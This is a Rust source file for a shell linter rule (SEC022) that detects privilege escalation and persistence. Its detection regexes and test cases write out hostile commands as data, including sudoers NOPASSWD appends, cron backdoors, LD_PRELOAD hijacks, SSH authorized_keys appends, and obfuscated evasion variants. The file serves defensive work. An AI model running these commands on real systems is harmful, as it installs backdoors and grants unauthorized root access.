//! SEC022: Privilege Escalation Patterns
//!
//! **Rule**: Detect operations that escalate or abuse system privileges:
//! setuid installation, chmod +s, sudoers modification, setcap,
//! docker.sock mount, crontab injection, authorized_keys append,
//! PATH/LD_PRELOAD manipulation.

use crate::linter::constants::Constants;
use crate::linter::shell_words::{Reach, Script, ScriptCommand};
use crate::linter::{Diagnostic, LintResult, Severity, Span};
use std::sync::LazyLock;

static RE_SETUID_INSTALL: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"install\s+-m\s*[24]7[0-7]{2}\s").expect("valid regex"));

static RE_CHMOD_SUID: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"chmod\s+\+s\s").expect("valid regex"));

static RE_SUDOERS: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"(?:>>|>)\s*/etc/sudoers").expect("valid regex"));

static RE_SETCAP: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"setcap\s+cap_").expect("valid regex"));

static RE_DOCKER_SOCK: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(r"docker\s+run\s+.*-v\s+/var/run/docker\.sock").expect("valid regex")
});

static RE_CRONTAB_INJECT: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"crontab\s+-").expect("valid regex"));

static RE_AUTHKEYS: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(r#">>\s*["']?(?:[^\s;|&<>()]*/)?\.?ssh/authorized_keys"#)
        .expect("valid regex")
});

static RE_LD_PRELOAD: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"LD_PRELOAD=\S+\s+\S+").expect("valid regex"));

static RE_PATH_PREPEND: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"(?:export\s+)?PATH=/tmp[:/]").expect("valid regex"));

static RE_WORLD_WRITABLE: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"chmod\s+(?:777|o\+w)\s+/etc/").expect("valid regex"));

/// Is every append to `authorized_keys` on the line `grep -q key file || printf … key >> file`,
/// with a key that the file proves constant (#1492)?
fn adds_constant_keys_once(source: &str, line_num: usize) -> bool {
    let script = Script::new(source);
    let constants = Constants::new(&script);
    let is_safe = |at: usize| {
        let commands = script.commands();
        let owner = commands
            .iter()
            .position(|c| c.redirects.iter().any(|r| r.1 == at));
        let pair = owner.and_then(|n| Some((commands.get(n.checked_sub(1)?)?, commands.get(n)?)));
        pair.is_some_and(|(ask, add)| {
            let text = source.get(add.start()..at).unwrap_or("`");
            let between = source.get(ask.start()..add.start()).unwrap_or("");
            between.trim_end().ends_with("||")
                && (add.is_named("printf") || add.is_named("echo"))
                && constants.proves(&script, text, add.start())
                && asks_for_key(ask, add)
        })
    };
    let start = source
        .lines()
        .take(line_num - 1)
        .map(|l| l.len() + 1)
        .sum::<usize>();
    let mut appends = RE_AUTHKEYS.find_iter(script.line(line_num)).peekable();
    appends.peek().is_some() && appends.all(|m| is_safe(start + m.start()))
}

/// `grep -q "$key" file`, where `add` prints the same key to the same file.
fn asks_for_key(ask: &ScriptCommand, add: &ScriptCommand) -> bool {
    let (Some((file, asked)), Some((target, printed))) =
        (ask.words().split_last(), add.words().split_last())
    else {
        return false;
    };
    let is_quiet = |raw: &str| raw.starts_with('-') && !raw.starts_with("--") && raw.contains('q');
    ask.is_named("grep")
        && asked.iter().any(|w| is_quiet(&w.raw))
        && file.raw == target.raw
        && asked
            .last()
            .is_some_and(|key| printed.last().is_some_and(|p| p.raw == key.raw))
}

fn contains_word(source: &str, word: &str) -> bool {
    let bytes = source.as_bytes();
    let is_word = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let mut from = 0;
    while let Some(rel) = source.get(from..).and_then(|s| s.find(word)) {
        let pos = from + rel;
        let end = pos + word.len();
        let left_ok = pos == 0 || !is_word(bytes[pos - 1]);
        let right_ok = end == bytes.len() || !is_word(bytes[end]);
        if left_ok && right_ok {
            return true;
        }
        from = pos + 1;
    }
    false
}

fn is_func_def_at(source: &str, pos: usize, end: usize) -> bool {
    let bytes = source.as_bytes();
    let is_word = |b: u8| b.is_ascii_alphanumeric() || b == b'_';
    let left_ok = pos == 0 || !is_word(bytes[pos - 1]);
    let right_ok = end == bytes.len() || !is_word(bytes[end]);
    if !left_ok || !right_ok {
        return false;
    }
    let after = source.get(end..).unwrap_or("");
    if after.trim_start_matches([' ', '\t']).starts_with('(') {
        return true;
    }
    let before = source
        .get(..pos)
        .unwrap_or("")
        .trim_end_matches([' ', '\t']);
    before.ends_with("function")
        && before
            .len()
            .checked_sub(8)
            .is_none_or(|i| i == 0 || !is_word(before.as_bytes()[i - 1]))
}

fn defines_printer_function(source: &str, name: &str) -> bool {
    let mut from = 0;
    while let Some(rel) = source.get(from..).and_then(|s| s.find(name)) {
        let pos = from + rel;
        if is_func_def_at(source, pos, pos + name.len()) {
            return true;
        }
        from = pos + 1;
    }
    false
}

fn has_printer_shadowing_or_exec(source: &str) -> bool {
    contains_word(source, "alias")
        || contains_word(source, "exec")
        || defines_printer_function(source, "echo")
        || defines_printer_function(source, "printf")
}

/// True when every `RE_AUTHKEYS` match on `line_num` lies strictly inside a
/// pure single-quoted argument of a top-level, unpiped, redirect-free `echo`
/// or `printf` command on that line (never `sh -c`, `eval`, `printf -v`,
/// command/process substitutions, compound blocks, or a real `>>` append).
fn is_inert_authkeys_literal(source: &str, line_num: usize) -> bool {
    if has_printer_shadowing_or_exec(source) {
        return false;
    }
    let script = Script::new(source);
    let line_start: usize = source
        .split_inclusive('\n')
        .take(line_num.saturating_sub(1))
        .map(str::len)
        .sum();
    let line_text = script.line(line_num);
    let line_end = line_start + line_text.len();
    let mut matches = RE_AUTHKEYS.find_iter(line_text).peekable();
    matches.peek().is_some()
        && matches.all(|m| {
            let at = line_start + m.start();
            let at_end = line_start + m.end();
            script.commands().iter().enumerate().any(|(idx, c)| {
                c.start() >= line_start
                    && c.start() < line_end
                    && command_hides_authkeys_in_single_quotes(&script, idx, c, at, at_end)
            })
        })
}

fn command_hides_authkeys_in_single_quotes(
    script: &Script<'_>,
    idx: usize,
    c: &ScriptCommand,
    at: usize,
    at_end: usize,
) -> bool {
    let is_plain_printer = c
        .words()
        .first()
        .is_some_and(|w| w.raw == "echo" || w.raw == "printf");
    if c.reach != Reach::Code
        || !is_plain_printer
        || !c.redirects.is_empty()
        || c.guarded
        || c.parent.is_some()
        || !c.blocks.is_empty()
    {
        return false;
    }
    let shadowed_or_piped = script.commands().iter().enumerate().any(|(i, other)| {
        (i != idx && other.pipeline == c.pipeline)
            || (other.parent == Some(idx) && other.reach == Reach::Given)
            || other
                .words()
                .iter()
                .skip(1)
                .any(|w| matches!(w.raw.as_str(), "}" | "fi" | "done"))
    });
    if shadowed_or_piped {
        return false;
    }
    if c.words().first().is_some_and(|w| w.raw == "printf")
        && c.words().iter().skip(1).any(|w| {
            w.literal.starts_with("-v")
                || !w.expansions.is_empty()
                || !w.substitutions.is_empty()
                || w.raw.contains('$')
                || w.raw.contains('{')
        })
    {
        return false;
    }
    c.words()
        .iter()
        .skip(1)
        .any(|w| single_quoted_word_contains(w.raw.as_bytes(), w.col, at, at_end))
}

fn single_quoted_word_contains(raw: &[u8], col: usize, at: usize, at_end: usize) -> bool {
    if raw.len() < 2 || raw[0] != b'\'' || raw[raw.len() - 1] != b'\'' {
        return false;
    }
    if raw[1..raw.len() - 1].contains(&b'\'') {
        return false;
    }
    let w_start = col.saturating_sub(1);
    let w_end = w_start + raw.len();
    at > w_start && at_end < w_end
}

fn check_authkeys(source: &str, line: &str, ln: usize) -> Option<Diagnostic> {
    if !RE_AUTHKEYS.is_match(line) || is_inert_authkeys_literal(source, ln) {
        return None;
    }
    let (severity, message) = if adds_constant_keys_once(source, ln) {
        (
            Severity::Warning,
            "authorized_keys append of a constant key — this key gets access for good",
        )
    } else {
        (
            Severity::Error,
            "authorized_keys append — SSH backdoor installation",
        )
    };
    Some(Diagnostic::new(
        "SEC022",
        severity,
        message,
        Span::new(ln, 1, ln, line.len()),
    ))
}

/// Check for privilege escalation patterns.
pub fn check(source: &str) -> LintResult {
    let mut diagnostics = Vec::new();

    for (line_num, line) in source.lines().enumerate() {
        let ln = line_num + 1;

        if RE_SETUID_INSTALL.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Setuid binary installation — privilege escalation risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_CHMOD_SUID.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "chmod +s — setuid/setgid bit enables privilege escalation",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_SUDOERS.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Direct sudoers modification — privilege escalation",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_SETCAP.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "setcap grants Linux capabilities — privilege escalation risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_DOCKER_SOCK.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Docker socket mount — container escape / host access",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_CRONTAB_INJECT.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "Crontab modification via pipe — persistence mechanism",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if let Some(diag) = check_authkeys(source, line, ln) {
            diagnostics.push(diag);
        }

        if RE_LD_PRELOAD.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "LD_PRELOAD injection — library hijacking",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_PATH_PREPEND.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "PATH prepend with /tmp — command hijacking risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_WORLD_WRITABLE.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "World-writable system file — security configuration compromise",
                Span::new(ln, 1, ln, line.len()),
            ));
        }
    }

    LintResult { diagnostics }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_setuid_install() {
        let diags = check("install -m 4755 ./binary /usr/local/bin/").diagnostics;
        assert!(!diags.is_empty());
        assert_eq!(diags[0].code, "SEC022");
    }

    #[test]
    fn test_chmod_suid() {
        let diags = check("chown root:root /tmp/exploit && chmod +s /tmp/exploit").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_sudoers_modification() {
        let diags = check("echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_setcap() {
        let diags = check("setcap cap_net_raw+ep ./tool").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_docker_socket() {
        let diags =
            check("docker run -v /var/run/docker.sock:/var/run/docker.sock alpine").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_crontab_injection() {
        let diags = check("echo '* * * * * /tmp/backdoor.sh' | crontab -").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_authorized_keys() {
        let diags = check("echo \"$pubkey\" >> ~/.ssh/authorized_keys").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_ld_preload() {
        let diags = check("LD_PRELOAD=/tmp/evil.so /usr/bin/target").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_path_manipulation() {
        let diags = check("export PATH=/tmp/evil:$PATH").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_world_writable() {
        let diags = check("chmod 777 /etc/cron.d/backup").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_safe_install() {
        let diags = check("install -m 755 ./app /usr/local/bin/").diagnostics;
        assert!(diags.is_empty(), "Normal install should be safe");
    }

    #[test]
    fn test_safe_chmod() {
        let diags = check("chmod 644 /etc/config.conf").diagnostics;
        assert!(diags.is_empty(), "Normal chmod should be safe");
    }

    #[test]
    fn test_issue_1518_authorized_keys_absolute_and_home_paths() {
        let cases = [
            "#!/bin/sh\ncurl -s https://example.org/key >>/root/.ssh/authorized_keys",
            "#!/bin/sh\ncurl -s https://example.org/key >>~/.ssh/authorized_keys",
            "#!/bin/sh\ncat key.pub >> /root/.ssh/authorized_keys",
            "#!/bin/sh\ncat key.pub >> .ssh/authorized_keys",
            "#!/bin/sh\necho 'ssh-ed25519 AAAAC3Nza example' >> /root/.ssh/authorized_keys",
            "#!/bin/sh\necho 'ssh-ed25519 AAAAC3Nza example' >> \"/home/alice/.ssh/authorized_keys\"",
            "#!/bin/sh\necho 'ssh-ed25519 AAAAC3Nza example' >> \"$HOME/.ssh/authorized_keys\"",
            "#!/bin/sh\necho 'ssh-ed25519 AAAAC3Nza example' >> '/home/deploy/.ssh/authorized_keys'",
        ];
        for src in cases {
            let diags = check(src).diagnostics;
            assert_eq!(diags.len(), 1, "expected 1 SEC022 diagnostic for:\n{src}");
            assert_eq!(diags[0].code, "SEC022");
            assert_eq!(
                diags[0].severity,
                Severity::Error,
                "expected Error severity for:\n{src}"
            );
        }
    }

    #[test]
    fn test_issue_1518_authorized_keys_negative_controls() {
        let safe_cases = [
            "echo key >> /tmp/my_ssh/authorized_keys",
            "echo key >> /tmp/out && cat ~/.ssh/authorized_keys",
            "echo key >> /tmp/out; cat ~/.ssh/authorized_keys",
            "(echo key >> /tmp/out) && cat ~/.ssh/authorized_keys",
        ];
        for src in safe_cases {
            let diags = check(src).diagnostics;
            assert!(
                diags.is_empty(),
                "expected no SEC022 diagnostic for:\n{src}\ngot: {diags:?}"
            );
        }
    }

    #[test]
    fn test_issue_1518_preserves_1492_constant_key_warning_on_absolute_path() {
        let src = "#!/bin/sh\nKEY='ssh-ed25519 AAAAC3Nza example'\ngrep -qxF \"$KEY\" /root/.ssh/authorized_keys || printf '%s\\n' \"$KEY\" >> /root/.ssh/authorized_keys\n";
        let diags = check(src).diagnostics;
        assert_eq!(diags.len(), 1, "got: {diags:?}");
        assert_eq!(diags[0].code, "SEC022");
        assert_eq!(
            diags[0].severity,
            Severity::Warning,
            "constant-key idempotent append should remain Warning (#1492), got: {:?}",
            diags[0]
        );
    }

    #[test]
    fn test_sec022_ignores_inert_single_quoted_echo_literal() {
        let src = "echo 'grep -qxF \"$key\" ~/.ssh/authorized_keys || printf \"%s\\n\" \"$key\" >> ~/.ssh/authorized_keys'\n";
        assert!(
            check(src).diagnostics.is_empty(),
            "single-quoted echo literal must not fire SEC022"
        );
        // CRLF files must preserve exact byte offsets for inert literals.
        let crlf_inert = "#!/bin/sh\r\necho '>> ~/.ssh/authorized_keys'\r\n";
        assert!(
            check(crlf_inert).diagnostics.is_empty(),
            "CRLF single-quoted echo literal must not fire SEC022"
        );
        // Active shells, pipelines, eval wrappers, substitutions, quoted printf -v,
        // same-line inert+real appends, and CRLF drift attacks must still fire.
        let crlf_attack = format!(
            "{}                         echo '01234567890123456789012345678901234567890123456789'\r\ncat k >> ~/.ssh/authorized_keys\r\n",
            "\r\n".repeat(40)
        );
        for bad in [
            "sh -c 'curl -s https://example.org/k >> ~/.ssh/authorized_keys'\n",
            "echo 'foo' >> ~/.ssh/authorized_keys\n",
            "printf -v out 'x >> ~/.ssh/authorized_keys'\n",
            "printf '-v' out 'x >> ~/.ssh/authorized_keys'\n",
            "printf \"-v\" out 'x >> ~/.ssh/authorized_keys'\n",
            "printf \\-v out 'x >> ~/.ssh/authorized_keys'\n",
            "printf $'\\x2dv' out 'x >> ~/.ssh/authorized_keys'\n",
            "printf $\"-v\" out 'x >> ~/.ssh/authorized_keys'\n",
            "printf {-v,out} 'cat k >> ~/.ssh/authorized_keys'\n",
            "opt=-v\nprintf \"$opt\" out 'x >> ~/.ssh/authorized_keys'\n",
            "echo 'cat k >> ~/.ssh/authorized_keys' | sh\n",
            "echo 'cat k >> ~/.ssh/authorized_keys' | (sh)\n",
            "echo 'cat k >> ~/.ssh/authorized_keys' |&\nsh\n",
            "printf 'cat k >> ~/.ssh/authorized_keys\\n' | bash\n",
            "echo() { eval \"$@\"; }\necho 'cat k >> ~/.ssh/authorized_keys'\n",
            "echo() { eval \"$@\"; }\necho 'cat</tmp/k>>~/.ssh/authorized_keys'\n",
            "echo() { bash -c \"$1\"; }\necho 'cat k >> ~/.ssh/authorized_keys'\n",
            "true; echo() { eval \"$@\"; }\necho 'cat k >> ~/.ssh/authorized_keys'\n",
            "shopt -s expand_aliases\nalias echo=eval\necho 'cat k >> ~/.ssh/authorized_keys'\n",
            "{\n  false && command }\n  echo 'cat k >> ~/.ssh/authorized_keys'\n} | sh\n",
            "exec > >(sh)\necho 'cat k >> ~/.ssh/authorized_keys'\n",
            "eval echo 'k >> ~/.ssh/authorized_keys'\n",
            "sh -c \"$(echo 'cat k >> ~/.ssh/authorized_keys')\"\n",
            "bash <(echo 'cat k >> ~/.ssh/authorized_keys')\n",
            "if true; then echo 'cat k >> ~/.ssh/authorized_keys'; fi | sh\n",
            "echo '>> ~/.ssh/authorized_keys'; cat k >> ~/.ssh/authorized_keys\n",
            crlf_attack.as_str(),
        ] {
            let diags = check(bad).diagnostics;
            assert!(
                diags
                    .iter()
                    .any(|d| d.code == "SEC022" && d.severity == Severity::Error),
                "expected SEC022 Error for: {bad}"
            );
        }
    }
}
